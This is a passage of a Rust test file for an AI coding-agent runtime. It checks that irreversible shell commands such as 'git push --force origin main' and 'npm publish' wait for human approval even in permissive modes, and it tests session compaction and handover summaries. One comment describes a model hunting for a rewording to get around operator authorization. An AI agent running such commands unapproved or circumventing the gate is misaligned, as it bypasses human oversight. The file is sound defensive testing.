    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta(
                "call_force",
                "shell",
                r#"{"command":"git push --force origin main","network":true}"#,
            ),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let runtime = AgentRuntime::new(client, registry)
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::Yolo));

    let mut rx = runtime.submit_user("push it").await;
    let events = drain(&mut rx).await;
    assert!(
        matches!(events.last(), Some(RuntimeEvent::ApprovalRequired { .. })),
        "an unauthorized irreversible command must park even under Yolo: {events:?}"
    );
}

/// …and neither does the other standing-consent channel. `auto_allow` is consent
/// to run a TOOL; this decision is about a command nobody has decided about, so
/// the strongest thing config can say (`shell`, in full) still leaves it parked.
#[tokio::test]
async fn standing_consents_never_cover_an_irreversible_command() {
    let workspace = tempfile::tempdir().unwrap();
    let (registry, _jobs) = crate::shell_tools::shell_tool_registry(workspace.path()).unwrap();
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta("call_publish", "shell", r#"{"command":"npm publish"}"#),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let config = crate::config::AgentConfig {
        approval_auto_allow: vec!["shell".to_string()],
        ..crate::config::AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_config(client, registry, config);

    let mut rx = runtime.submit_user("publish it").await;
    let events = drain(&mut rx).await;
    assert!(
        matches!(events.last(), Some(RuntimeEvent::ApprovalRequired { .. })),
        "an irreversible command must park even with `shell` in auto_allow: {events:?}"
    );
}

/// The headless denial notes have to name the real remedy: all four unattended
/// consumers (headless `-p`, `serve --approval-mode autonomous`, the eval harness
/// and this crate's own tests) reach the model through this one function, and a
/// generic "nobody is here" would send it looking for a spelling that gets around
/// something the operator has to authorize instead.
#[test]
fn the_unattended_denial_note_names_the_floor_it_hit() {
    let request = |tool: &str, authority| crate::tool::ApprovalRequest {
        approval_id: crate::ApprovalId::new(),
        authority,
        network: false,
        call_id: "c1".to_string(),
        tool_name: tool.to_string(),
        description: "run".to_string(),
        arguments: serde_json::json!({ "command": "git push --force" }),
        risk_level: crate::execution_policy::RiskLevel::High,
        requires_sandbox: true,
        read_only: false,
        matched_rule: None,
        justification: None,
        resolved_target: None,
        preview: None,
        safety_notes: Vec::new(),
    };

    let floor =
        crate::unattended_denial_note(&request("shell", crate::ApprovalAuthority::HumanOnly));
    assert!(
        floor.contains("allow_irreversible"),
        "the floor's remedy is a config entry, and the note must say so: {floor}"
    );
    assert!(
        !floor.contains("auto_allow"),
        "and must not send the model after a consent no mode may give: {floor}"
    );

    // A root grant keeps its own note, and an ordinary gated call keeps the
    // generic one — so the new arm is not swallowing either.
    assert!(
        crate::unattended_denial_note(&request(
            "request_write_root",
            crate::ApprovalAuthority::HumanOnly
        ))
        .contains("--add-dir")
    );
    let generic = crate::unattended_denial_note(&request(
        "shell",
        crate::ApprovalAuthority::AutomaticAllowed,
    ));
    assert!(generic.contains("auto_allow"), "{generic}");

    let mut piped = request("shell", crate::ApprovalAuthority::AutomaticAllowed);
    piped.arguments = serde_json::json!({"command": "cargo test 2>&1 | tail -80"});
    let policy = crate::execution_policy::ExecPolicy::default();
    use crate::execution_policy::PolicyVerdict;
    assert!(matches!(
        policy.evaluate_tool("shell", &piped.arguments).verdict,
        PolicyVerdict::NeedsApproval { .. }
    ));
    assert_eq!(
        policy
            .evaluate_tool("shell", &serde_json::json!({"command":"cargo test"}))
            .verdict,
        PolicyVerdict::Allow
    );
    let note = crate::unattended_denial_note(&piped);
    assert!(
        note.contains("cargo test") && note.contains("grep_files"),
        "{note}"
    );
    piped.network = true;
    assert!(!crate::unattended_denial_note(&piped).contains("submit the test command"));
    piped.network = false;
    piped.authority = crate::ApprovalAuthority::HumanOnly;
    assert!(!crate::unattended_denial_note(&piped).contains("submit the test command"));
}

/// Scripted like [`ScriptedClient`], and keeps every request it was sent, as
/// JSON, so a test can read what a side request (the handover summarizer)
/// actually carried.
struct CapturingClient {
    scripts: Mutex<Vec<Vec<AgentEvent>>>,
    requests: Arc<Mutex<Vec<serde_json::Value>>>,
}

#[async_trait::async_trait]
impl LlmClient for CapturingClient {
    fn provider_name(&self) -> &'static str {
        "capturing"
    }

    fn model(&self) -> &str {
        "capturing-model"
    }

    async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
        self.requests
            .lock()
            .unwrap()
            .push(serde_json::to_value(&request).unwrap());
        let events = {
            let mut scripts = self.scripts.lock().unwrap();
            if scripts.is_empty() {
                Vec::new()
            } else {
                scripts.remove(0)
            }
        };
        let stream = try_stream! {
            for event in events {
                yield event;
            }
        };
        let stream: Pin<Box<dyn Stream<Item = AgentResult<AgentEvent>> + Send>> = Box::pin(stream);
        Ok(stream)
    }
}

fn ok_turn() -> Vec<AgentEvent> {
    vec![
        AgentEvent::TextDelta {
            text: "ok".to_string(),
        },
        AgentEvent::finish("stop"),
    ]
}

#[tokio::test]
async fn restoring_round_ten_keeps_its_files_attachments_and_context() {
    // Round ten must stay restorable after more than twenty later snapshots.
    const LAST_ROUND: usize = 32;
    let parent = tempfile::tempdir().unwrap();
    let workspace = parent.path().join("original");
    std::fs::create_dir(&workspace).unwrap();
    let workspace = crate::canonicalize(&workspace).unwrap();
    let source_a = parent.path().join("ten.gif");
    let source_b = parent.path().join("eleven.gif");
    std::fs::write(&source_a, b"GIF89a-from-round-ten").unwrap();
    std::fs::write(&source_b, b"GIF89a-from-round-eleven").unwrap();
    let version = workspace.join("version.txt");
    #[cfg(unix)]
    std::os::unix::fs::symlink(&version, workspace.join("current.txt")).unwrap();
    let tool_output = "unabridged round ten output\n".repeat(650);
    let arguments = serde_json::json!({"message": &tool_output}).to_string();
    let mut script = Vec::new();
    for round in 1..=LAST_ROUND {
        if round == 10 {
            script.push(vec![
                AgentEvent::ToolCallDelta {
                    delta: tool_call_delta("read-ten", AutoEchoTool::NAME, &arguments),
                },
                AgentEvent::finish("tool_calls"),
            ]);
        }
        script.push(ok_turn());
    }
    script.push(vec![AgentEvent::Error {
        message: "image too large".into(),
    }]);
    script.push(ok_turn());
    let mut tools = ToolRegistry::default();
    tools.register(AutoEchoTool).unwrap();
    let config = AgentConfig::builtin();
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(script),
        tools,
        "system",
        &workspace,
        &config,
    )
    .unwrap()
    .with_checkpoints(&workspace, &mut Vec::new());
    for round in 1..=LAST_ROUND {
        std::fs::write(&version, round.to_string()).unwrap();
        if round == 10 {
            std::fs::write(workspace.join("ten.txt"), "exists at the checkpoint").unwrap();
        }
        if round == 11 {
            std::fs::remove_file(workspace.join("ten.txt")).unwrap();
            std::fs::write(workspace.join("later.txt"), "future").unwrap();
        }
        let prompt = format!("round {round}");
        let turn = match round {
            10 => UserTurn::with_images(prompt, vec![source_a.clone()]),
            11 => UserTurn::with_images(prompt, vec![source_b.clone()]),
            _ => prompt.into(),
        };
        let events = drain(&mut runtime.submit_user(turn).await).await;
        assert!(matches!(
            events.last(),
            Some(RuntimeEvent::TurnFinished { .. })
        ));
    }
    drain(
        &mut runtime
            .submit_user(UserTurn::with_images("rejected draft", vec![source_b]))
            .await,
    )
    .await;
    std::fs::remove_file(source_a).unwrap();
    folded(compact(&runtime, None).await);
    assert!(runtime.flush_session().await.is_none());

    let source_id = runtime.session_id().await.unwrap();
    let store = crate::JsonSessionStore::for_pinned_workspace(&workspace).unwrap();
    let source_record = store.load(&source_id).unwrap();
    let cancel = CancellationToken::new();
    let pending = store.prepare_restore(&source_id, "10", &cancel).unwrap();
    assert_eq!(pending.point.round, 10);
    let fork = pending.commit();
    assert_ne!(fork.id, source_id);
    assert_eq!(fork.turns.len(), 10);
    assert_eq!(
        std::fs::read_to_string(fork.workspace.join("version.txt")).unwrap(),
        "10"
    );
    assert!(fork.workspace.join("ten.txt").is_file());
    assert!(!fork.workspace.join("later.txt").exists());
    assert_eq!(
        std::fs::read_to_string(&version).unwrap(),
        LAST_ROUND.to_string()
    );
    assert_eq!(store.load(&source_id).unwrap(), source_record);
    #[cfg(unix)]
    assert_eq!(
        std::fs::read_link(fork.workspace.join("current.txt")).unwrap(),
        fork.workspace.join("version.txt")
    );

    let archived_image = fork
        .entries
        .iter()
        .find_map(|entry| match &entry.kind {
            crate::EntryKind::User { content } => content.images().next(),
            _ => None,
        })
        .unwrap();
    assert!(archived_image.path().starts_with(&fork.workspace));
    assert_eq!(archived_image.read().unwrap(), b"GIF89a-from-round-ten");
    assert_eq!(
        std::fs::read_dir(fork.workspace.join(".deep-code/images"))
            .unwrap()
            .count(),
        1
    );
    let saved_output = fork
        .entries
        .iter()
        .find_map(|entry| match &entry.kind {
            crate::EntryKind::Assistant { exchanges, .. } => exchanges
                .first()
                .and_then(|exchange| exchange.result.as_ref())
                .and_then(|result| result.details.as_ref())
                .and_then(|details| details["content_storage"]["path"].as_str()),
            _ => None,
        })
        .unwrap();
    assert_eq!(
        std::fs::read_to_string(fork.workspace.join(saved_output)).unwrap(),
        format!("read_file: {tool_output}")
    );

    let fork_store = crate::JsonSessionStore::for_pinned_workspace(&fork.workspace).unwrap();
    assert_eq!(fork_store.load(&fork.id).unwrap(), fork);
    let requests = Arc::new(Mutex::new(Vec::new()));
    let branch = AgentRuntime::from_session_record(
        CapturingClient {
            scripts: Mutex::new(vec![ok_turn()]),
            requests: Arc::clone(&requests),
        },
        ToolRegistry::default(),
        fork,
        fork_store,
        config,
    );
    drain(&mut branch.submit_user("continue branch").await).await;
    let request = requests.lock().unwrap()[0].to_string();
    assert!(request.contains("round 10"));
    assert!(request.contains("data:image/gif;base64,"));
    for discarded in ["round 11", "round 12", "rejected draft"] {
        assert!(!request.contains(discarded));
    }
    assert_eq!(runtime.unsent_messages().await.len(), 1);
    branch.shutdown().await;
    runtime.shutdown().await;
}

#[tokio::test]
async fn compaction_archives_original_entries_across_multiple_folds_and_export() {
    let source = tempfile::tempdir().unwrap();
    let workspace = crate::canonicalize(source.path()).unwrap();
    let image = crate::snapshot_bytes(&workspace, b"GIF89a-original-image").unwrap();
    let (client, _) = HandoverClient::new(|_| Ok(ok_turn()));
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        &workspace,
        &AgentConfig::builtin(),
    )
    .unwrap();
    let id = runtime.session_id().await.unwrap();
    for index in 0..12 {
        let prompt = format!("turn {index}");
        let input = if index == 0 {
            UserTurn::with_labeled_images(
                prompt,
                vec![(UserImage::Saved(image.clone()), String::new())],
            )
        } else {
            prompt.into()
        };
        drain(&mut runtime.submit_user(input).await).await;
        if index == 5 {
            let blocking_file = workspace.join(".deep-code/sessions/archives");
            let previous = runtime.session_messages().await;
            std::fs::write(&blocking_file, "").unwrap();
            assert!(matches!(
                compact(&runtime, None).await,
                CompactNowOutcome::Failed(reason) if reason.contains("archive the original transcript")
            ));
            assert_eq!(runtime.session_messages().await, previous);
            std::fs::remove_file(blocking_file).unwrap();
        }
        if index == 5 || index == 11 {
            folded(compact(&runtime, None).await);
        }
    }
    assert!(runtime.flush_session().await.is_none());
    assert!(
        !runtime
            .session_messages()
            .await
            .iter()
            .any(|message| message.content.text() == "turn 0")
    );

    let source_store = crate::JsonSessionStore::for_pinned_workspace(&workspace).unwrap();
    let destination = tempfile::tempdir().unwrap();
    let original = source_store.load(&id).unwrap();
    let exported = source_store.export_bundle(&id, destination.path()).unwrap();
    let exported_store =
        crate::JsonSessionStore::for_pinned_workspace(&exported.workspace).unwrap();
    for (store, record) in [(source_store, original), (exported_store, exported)] {
        let transcript = store
            .transcript_entries(&record, &CancellationToken::new())
            .unwrap();
        let user_entries: Vec<_> = transcript
            .iter()
            .filter_map(|entry| match &entry.kind {
                crate::EntryKind::User { content } => Some(content),
                _ => None,
            })
            .collect();
        assert_eq!(
            user_entries
                .iter()
                .map(|content| content.text())
                .collect::<Vec<_>>(),
            (0..12)
                .map(|index| format!("turn {index}"))
                .collect::<Vec<_>>()
        );
        let attachment = user_entries[0].images().next().unwrap();
        assert!(attachment.path().starts_with(&record.workspace));
        assert_eq!(attachment.read().unwrap(), b"GIF89a-original-image");
        assert_eq!(transcript.len(), 25);
    }
    runtime.shutdown().await;
}

/// `/compact` asks the current model for a handover of the archived range.
/// The tool-less request carries the user's focus and the archived entries.
/// The reply becomes the compaction entry the next request is built on.
#[tokio::test]
async fn compaction_asks_the_model_for_a_handover_summary() {
    let handover = "# 会话交接摘要 / Session handover\n## 任务与目标 / Task and goals\n- prompt 0 asked for the thing";
    let mut scripts: Vec<Vec<AgentEvent>> = (0..6).map(|_| ok_turn()).collect();
    scripts.push(vec![
        AgentEvent::TextDelta {
            text: handover.to_string(),
        },
        AgentEvent::finish("stop"),
    ]);
    let requests = Arc::new(Mutex::new(Vec::new()));
    let client = CapturingClient {
        scripts: Mutex::new(scripts),
        requests: Arc::clone(&requests),
    };
    let mut runtime =
        AgentRuntime::with_config(client, ToolRegistry::default(), AgentConfig::builtin())
            .with_compact_instructions(Some("- always keep the failing test names".to_string()));
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }

    runtime.config.model = "pro".to_string();
    let report = folded(compact(&runtime, Some("只关心 prompt 0")).await);
    assert!(!report.cut_short, "{report:?}");
    assert_eq!(report.summary, handover);
    // u0 a0 u1 a1 u2 a2 u3: the five-entry tail starts at a3.
    assert_eq!(report.archived_entries, 7);

    let sent = requests.lock().unwrap().clone();
    assert_eq!(sent.len(), 7, "one summarizer request after six turns");
    assert_eq!(sent[5]["model"], DEEPSEEK_FLASH);
    let request = &sent[6];
    assert_eq!(request["model"], DEEPSEEK_V4_PRO);
    assert!(
        request
            .get("tools")
            .is_none_or(|tools| tools.as_array().is_some_and(Vec::is_empty)),
        "the summarizer reads, it does not call tools: {request}"
    );
    assert_eq!(request["messages"][0]["role"], "system");
    assert!(
        request["messages"][0]["content"]
            .as_str()
            .unwrap()
            .contains("Session handover")
    );
    let brief = request["messages"][1]["content"].as_str().unwrap();
    assert!(brief.contains("只关心 prompt 0"), "{brief}");
    assert!(
        brief.contains("Compaction instructions from AGENTS.md")
            && brief.contains("- always keep the failing test names"),
        "the project's standing instructions ride every handover: {brief}"
    );
    assert!(
        brief.find("always keep the failing test names").unwrap()
            < brief.find("只关心 prompt 0").unwrap(),
        "standing instructions come before the one-off focus: {brief}"
    );
    assert!(
        brief.contains("prompt 0") && brief.contains("prompt 3"),
        "{brief}"
    );
    assert!(
        !brief.contains("prompt 4") && !brief.contains("prompt 5"),
        "the retained tail is not summarized: {brief}"
    );

    // The session now opens with the handover (this runtime has no system
    // prompt), and the retained tail follows it verbatim.
    let wire = runtime.session_messages().await;
    assert!(wire[0].content.text().contains(handover), "{:?}", wire[0]);
    assert!(
        wire.iter()
            .any(|message| message.content.text() == "prompt 5")
    );
}

/// When the summarizer fails — here the provider answers with an error — a
/// hand-run compaction folds nothing and says why. The mechanical digest it
/// used to write instead was permanent: the originals were gone, and every
/// later turn built on one clipped line per message.
#[tokio::test]
async fn a_failed_summary_leaves_the_history_untouched() {
    let mut scripts: Vec<Vec<AgentEvent>> = (0..6).map(|_| ok_turn()).collect();
    scripts.push(vec![AgentEvent::Error {
        message: "summarizer boom".to_string(),
    }]);
    let client = CapturingClient {
        scripts: Mutex::new(scripts),
        requests: Arc::new(Mutex::new(Vec::new())),
    };
    let runtime = AgentRuntime::with_config(
        client,
        ToolRegistry::default(),
        crate::config::AgentConfig::builtin(),
    );
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let before = runtime.session_messages().await;
    let outcome = compact(&runtime, None).await;
    assert!(
        matches!(&outcome, CompactNowOutcome::Failed(reason) if reason.contains("summarizer boom")),
        "{outcome:?}"
    );
    assert_eq!(
        runtime.session_messages().await,
        before,
        "nothing was folded"
    );
}

/// Whether a request is the handover summarizer's, by its instructions.
fn is_handover_request(request: &ChatRequest) -> bool {
    request
        .messages
        .first()
        .is_some_and(|message| message.content.text().contains("Session handover"))
}

/// Ordinary turns get `ok_turn`; the handover summarizer gets whatever
/// `handover` produces for its n-th request (0-based), and every handover is
/// counted.
struct HandoverClient {
    handovers: Arc<Mutex<usize>>,
    handover: Box<dyn Fn(usize) -> AgentResult<Vec<AgentEvent>> + Send + Sync>,
}

impl HandoverClient {
    fn new(
        handover: impl Fn(usize) -> AgentResult<Vec<AgentEvent>> + Send + Sync + 'static,
    ) -> (Self, Arc<Mutex<usize>>) {
        let handovers = Arc::new(Mutex::new(0));
        (
            Self {
                handovers: Arc::clone(&handovers),
                handover: Box::new(handover),
            },
            handovers,
        )
    }
}

#[async_trait::async_trait]
impl LlmClient for HandoverClient {
    fn provider_name(&self) -> &'static str {
        "handover"
    }

    fn model(&self) -> &str {
        "handover-model"
    }

    async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
        let events = if is_handover_request(&request) {
            let index = {
                let mut handovers = self.handovers.lock().unwrap();
                *handovers += 1;
                *handovers - 1
            };
            (self.handover)(index)?
        } else {
            ok_turn()
        };
        let stream = try_stream! {
            for event in events {
                yield event;
            }
        };
        let stream: Pin<Box<dyn Stream<Item = AgentResult<AgentEvent>> + Send>> = Box::pin(stream);
        Ok(stream)
    }
}

fn handover_reply(text: &str) -> Vec<AgentEvent> {
    vec![
        AgentEvent::TextDelta {
            text: text.to_string(),
        },
        AgentEvent::finish("stop"),
    ]
}

/// The offline backend answers every request with its setup hint. Taken for a
/// handover, that hint replaced the archived history — on `/compact`, and on a
/// threshold fold just the same. Neither may ask it.
#[tokio::test]
async fn the_offline_backend_is_never_asked_for_a_handover() {
    let client = crate::echo_client::EchoClient::new(crate::i18n::SharedLang::default());
    let config = crate::config::AgentConfig {
        compaction_threshold: Some(1),
        ..crate::config::AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_config(client, ToolRegistry::default(), config);
    let mut events = Vec::new();
    for index in 0..6 {
        let mut rx = runtime
            .submit_user(format!("decision {index}: keep the parser API"))
            .await;
        events.extend(drain(&mut rx).await);
    }
    assert!(
        !events.iter().any(|event| matches!(
            event,
            RuntimeEvent::CompactionStarted | RuntimeEvent::CompactionApplied { .. }
        )),
        "{events:?}"
    );

    assert_eq!(compact(&runtime, None).await, CompactNowOutcome::Offline);
    let wire = runtime.session_messages().await;
    assert!(
        wire.iter()
            .any(|message| message.content.text() == "decision 0: keep the parser API"),
        "the archived turns are still there: {wire:?}"
    );
    assert!(
        !wire
            .iter()
            .any(|message| message.content.text().contains("会话摘要")),
        "{wire:?}"
    );
}

/// The turn's cancel token stays cancelled after an Esc until the next turn
/// begins. `/compact` raced it, so the natural recovery step — cancel a
/// wandering turn, then compact — failed on the first poll every time, without
/// sending a request, and folded mechanically.
#[tokio::test]
async fn compacting_after_a_cancelled_turn_still_asks_the_model() {
    struct HangingTurnClient {
        calls: Mutex<usize>,
        started: Arc<tokio::sync::Notify>,
        handovers: Arc<Mutex<usize>>,
    }

    #[async_trait::async_trait]
    impl LlmClient for HangingTurnClient {
        fn provider_name(&self) -> &'static str {
            "hanging"
        }

        fn model(&self) -> &str {
            "hanging"
        }

        async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
            if is_handover_request(&request) {
                *self.handovers.lock().unwrap() += 1;
                let stream = try_stream! {
                    yield AgentEvent::TextDelta { text: "# handover\n- the model wrote this".to_string() };
                    yield AgentEvent::finish("stop");
                };
                return Ok(Box::pin(stream));
            }
            let call = {
                let mut calls = self.calls.lock().unwrap();
                *calls += 1;
                *calls
            };
            if call <= 6 {
                let stream = try_stream! {
                    for event in ok_turn() {
                        yield event;
                    }
                };
                return Ok(Box::pin(stream));
            }
            self.started.notify_one();
            let stream = try_stream! {
                std::future::pending::<()>().await;
                yield AgentEvent::finish("stop");
            };
            Ok(Box::pin(stream))
        }
    }

    let started = Arc::new(tokio::sync::Notify::new());
    let handovers = Arc::new(Mutex::new(0));
    let runtime = AgentRuntime::with_config(
        HangingTurnClient {
            calls: Mutex::new(0),
            started: Arc::clone(&started),
            handovers: Arc::clone(&handovers),
        },
        ToolRegistry::default(),
        crate::config::AgentConfig::builtin(),
    );
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let mut rx = runtime.submit_user("prompt 6, cancelled with Esc").await;
    started.notified().await;
    drop(runtime.cancel_turn().await);
    let events = drain(&mut rx).await;
    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::TurnCancelled { .. })),
        "{events:?}"
    );

    let report = folded(compact(&runtime, Some("keep the parser decisions")).await);
    assert_eq!(report.summary, "# handover\n- the model wrote this");
    assert_eq!(*handovers.lock().unwrap(), 1, "the summarizer was asked");
}

/// The summarizer's request gets the turn requests' open-phase retry: a 503 at
/// a busy hour is answered by the next attempt, not by giving up the fold.
#[tokio::test]
async fn the_handover_request_is_retried_after_a_transient_error() {
    let (client, handovers) = HandoverClient::new(|index| {
        if index == 0 {
            Err(AgentError::Api {
                status: reqwest::StatusCode::SERVICE_UNAVAILABLE,
                message: "busy".to_string(),
            })
        } else {
            Ok(handover_reply("# handover\n- written on the second try"))
        }
    });
    let runtime = AgentRuntime::with_config(
        client,
        ToolRegistry::default(),
        crate::config::AgentConfig::builtin(),
    );
    for index in 0..6 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let report = folded(compact(&runtime, None).await);
    assert_eq!(report.summary, "# handover\n- written on the second try");
    assert_eq!(*handovers.lock().unwrap(), 2);
}

/// An Esc while a threshold fold waits on the summarizer ends the turn and
/// folds nothing. It used to commit the mechanical digest on the way out —
/// permanently, though the next turn would have had the time to ask again.
#[tokio::test]
async fn an_esc_during_a_threshold_compaction_folds_nothing() {
    struct StallingHandoverClient {
        started: Arc<tokio::sync::Notify>,
    }

    #[async_trait::async_trait]
    impl LlmClient for StallingHandoverClient {
        fn provider_name(&self) -> &'static str {
            "stalling"
        }

        fn model(&self) -> &str {
            "stalling"
        }

        async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
            if !is_handover_request(&request) {
                let stream = try_stream! {
                    for event in ok_turn() {
                        yield event;
                    }
                };
                return Ok(Box::pin(stream));
            }
            let started = self.started.clone();
            let stream = try_stream! {
                yield AgentEvent::Usage {usage: Usage {prompt_cache_hit_tokens: Some(9), ..Usage::default()}};
                started.notify_one();
                std::future::pending::<()>().await;
            };
            Ok(Box::pin(stream))
        }
    }

    let started = Arc::new(tokio::sync::Notify::new());
    let config = crate::config::AgentConfig {
        compaction_threshold: Some(1),
        ..crate::config::AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_config(
        StallingHandoverClient {
            started: Arc::clone(&started),
        },
        ToolRegistry::default(),
        config,
    );
    let mut turn = 0;
    let events = loop {
        let mut rx = runtime.submit_user(format!("prompt {turn}")).await;
        let mut events = Vec::new();
        let stalled = loop {
            tokio::select! {
                () = started.notified() => break true,
                event = rx.recv() => match event {
                    Some(event) => events.push(event),
                    None => break false,
                },
            }
        };
        if stalled {
            drop(runtime.cancel_turn().await);
            events.extend(drain(&mut rx).await);
            break events;
        }
        turn += 1;
        assert!(turn < 10, "the threshold fold never started");
    };

    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::CompactionStarted)),
        "the wait was announced: {events:?}"
    );
    assert!(
        !events.iter().any(|event| matches!(
            event,
            RuntimeEvent::CompactionApplied { .. } | RuntimeEvent::Warning { .. }
        )),
        "{events:?}"
    );
    assert!(
        matches!(events.last(), Some(RuntimeEvent::TurnCancelled { .. })),
        "{events:?}"
    );
    let wire = runtime.session_messages().await;
    assert!(
        wire.iter()
            .any(|message| message.content.text() == "prompt 0"),
        "{wire:?}"
    );
    assert!(
        !wire
            .iter()
            .any(|message| message.content.text().contains("会话摘要")),
        "{wire:?}"
    );
    assert_eq!(runtime.state.lock().await.session_cache_hit_tokens, 9);
}

/// Small tool steps after an ordinary history fold do not each incur a new handover.
#[tokio::test]
async fn small_tool_batches_do_not_repeat_a_threshold_compaction() {
    struct StepClient {
        normal: Mutex<usize>,
    }

    #[async_trait::async_trait]
    impl LlmClient for StepClient {
        fn provider_name(&self) -> &'static str {
            "step"
        }

        fn model(&self) -> &str {
            "step"
        }

        async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
            assert_eq!(request.model, DEEPSEEK_V4_PRO);
            let events = if is_handover_request(&request) {
                handover_reply("# handover")
            } else {
                let n = {
                    let mut normal = self.normal.lock().unwrap();
                    *normal += 1;
                    *normal
                };
                // Requests 1..=3: three short turns. 4..=7: the tool steps of
                // the fourth turn, which then answers.
                if (4..=7).contains(&n) {
                    vec![
                        AgentEvent::ToolCallDelta {
                            delta: tool_call_delta(
                                &format!("call_{n}"),
                                MockEchoTool::NAME,
                                r#"{"message":"hi"}"#,
                            ),
                        },
                        AgentEvent::finish("tool_calls"),
                    ]
                } else {
                    ok_turn()
                }
            };
            let stream = try_stream! {
                for event in events {
                    yield event;
                }
            };
            Ok(Box::pin(stream))
        }
    }

    let config = crate::config::AgentConfig {
        model: DEEPSEEK_V4_PRO.into(),
        compaction_threshold: Some(1),
        ..crate::config::AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_config(
        StepClient {
            normal: Mutex::new(0),
        },
        ToolRegistry::with_mock_tools(),
        config,
    )
    .with_permission_mode(crate::execution_policy::SharedPermissionMode::new(
        crate::execution_policy::PermissionMode::Yolo,
    ));
    for index in 0..3 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let mut rx = runtime.submit_user("prompt 3: a multi-step task").await;
    let events = drain(&mut rx).await;

    let started = events
        .iter()
        .filter(|event| matches!(event, RuntimeEvent::CompactionStarted))
        .count();
    let applied: Vec<usize> = events
        .iter()
        .enumerate()
        .filter(|(_, event)| matches!(event, RuntimeEvent::CompactionApplied { .. }))
        .map(|(at, _)| at)
        .collect();
    assert_eq!(started, 1, "one summarizer request in the turn: {events:?}");
    assert_eq!(applied.len(), 1, "{events:?}");
    let started_at = events
        .iter()
        .position(|event| matches!(event, RuntimeEvent::CompactionStarted))
        .unwrap();
    assert!(started_at < applied[0], "{events:?}");
    assert!(
        matches!(events.last(), Some(RuntimeEvent::TurnFinished { .. })),
        "{events:?}"
    );
}

/// A threshold fold whose summarizer fails is skipped, said so, and not tried
/// again before every later step of the same turn.
#[tokio::test]
async fn a_failed_threshold_compaction_is_skipped_for_the_turn() {
    struct FailingSummaryClient {
        normal: Mutex<usize>,
        handovers: Arc<Mutex<usize>>,
    }

    #[async_trait::async_trait]
    impl LlmClient for FailingSummaryClient {
        fn provider_name(&self) -> &'static str {
            "failing-summary"
        }

        fn model(&self) -> &str {
            "failing-summary"
        }

        async fn stream_chat(&self, request: ChatRequest) -> AgentResult<AgentEventStream> {
            let events = if is_handover_request(&request) {
                *self.handovers.lock().unwrap() += 1;
                vec![AgentEvent::Error {
                    message: "summarizer boom".to_string(),
                }]
            } else {
                let n = {
                    let mut normal = self.normal.lock().unwrap();
                    *normal += 1;
                    *normal
                };
                // Three short turns, then a fourth that takes three tool steps:
                // each step is a point where the fold could be tried again.
                if (4..=6).contains(&n) {
                    vec![
                        AgentEvent::ToolCallDelta {
                            delta: tool_call_delta(
                                &format!("call_{n}"),
                                MockEchoTool::NAME,
                                r#"{"message":"hi"}"#,
                            ),
                        },
                        AgentEvent::finish("tool_calls"),
                    ]
                } else {
                    ok_turn()
                }
            };
            let stream = try_stream! {
                for event in events {
                    yield event;
                }
            };
            Ok(Box::pin(stream))
        }
    }

    let handovers = Arc::new(Mutex::new(0));
    let config = crate::config::AgentConfig {
        compaction_threshold: Some(1),
        ..crate::config::AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_config(
        FailingSummaryClient {
            normal: Mutex::new(0),
            handovers: Arc::clone(&handovers),
        },
        ToolRegistry::with_mock_tools(),
        config,
    )
    .with_permission_mode(crate::execution_policy::SharedPermissionMode::new(
        crate::execution_policy::PermissionMode::Yolo,
    ));
    for index in 0..3 {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        drain(&mut rx).await;
    }
    let mut rx = runtime.submit_user("prompt 3: a multi-step task").await;
    let events = drain(&mut rx).await;

    assert_eq!(
        *handovers.lock().unwrap(),
        1,
        "tried once in the turn, not before every step: {events:?}"
    );
    let skipped = crate::tr_with(
        crate::i18n::Lang::En,
        crate::TextId::CompactionSkipped,
        &[("reason", "summarizer boom")],
    );
    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::Warning { message } if *message == skipped)),
        "{events:?}"
    );
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::CompactionApplied { .. })),
        "{events:?}"
    );
    assert!(
        matches!(events.last(), Some(RuntimeEvent::TurnFinished { .. })),
        "the turn goes on with the history it had: {events:?}"
    );
    let wire = runtime.session_messages().await;
    assert!(
        wire.iter()
            .any(|message| message.content.text() == "prompt 0"),
        "{wire:?}"
    );
}

#[tokio::test]
async fn summary_finish_reason_decides_whether_to_keep_mark_or_discard_the_text() {
    for (reason, completion_tokens) in [
        ("length", None),
        ("stop", Some(12_000)),
        ("content_filter", Some(3)),
        ("insufficient_system_resource", None),
        ("aborted", None),
        ("unknown_reason", None),
    ] {
        let (client, _) = HandoverClient::new(move |_| {
            let mut events = vec![
                AgentEvent::TextDelta {
                    text: "# handover".into(),
                },
                AgentEvent::finish(reason),
            ];
            if let Some(tokens) = completion_tokens {
                let usage = AgentEvent::Usage {
                    usage: Usage {
                        completion_tokens: Some(tokens),
                        prompt_cache_hit_tokens: Some(7),
                        ..Usage::default()
                    },
                };
